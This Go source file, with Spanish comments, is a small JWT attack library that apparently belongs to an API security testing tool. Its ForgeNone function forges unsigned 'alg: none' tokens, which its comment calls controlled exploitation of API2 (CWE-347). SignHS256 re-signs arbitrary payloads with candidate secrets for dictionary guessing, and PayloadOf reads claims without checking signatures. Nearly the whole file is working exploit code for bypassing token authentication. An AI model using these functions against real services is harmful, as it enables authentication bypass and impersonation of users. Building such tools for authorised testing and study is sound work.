package jwt

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"strings"
)

func b64(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

// ForgeNone construye un JWT alg:none (payload dict dado, firma vacía).
// Esto es la explotación controlada de API2 (CWE-347).
func ForgeNone(payload map[string]any) (string, error) {
	h := map[string]string{"alg": "none", "typ": "JWT"}
	hb, _ := json.Marshal(h)
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	return fmt.Sprintf("%s.%s.", b64(hb), b64(pb)), nil
}

// SignHS256 re-firma un payload con una clave candidata (fuerza de diccionario acotada).
func SignHS256(payload map[string]any, secret string) (string, error) {
	h := map[string]string{"alg": "HS256", "typ": "JWT"}
	hb, _ := json.Marshal(h)
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}
	signing := b64(hb) + "." + b64(pb)
	mac := hmac.New(sha256.New, []byte(secret))
	mac.Write([]byte(signing))
	return signing + "." + b64(mac.Sum(nil)), nil
}

// PayloadOf decodifica el payload sin verificar firma (solo para análisis).
func PayloadOf(token string) (map[string]any, error) {
	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		return nil, fmt.Errorf("token malformado")
	}
	pb, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil, err
	}
	var out map[string]any
	return out, json.Unmarshal(pb, &out)
}
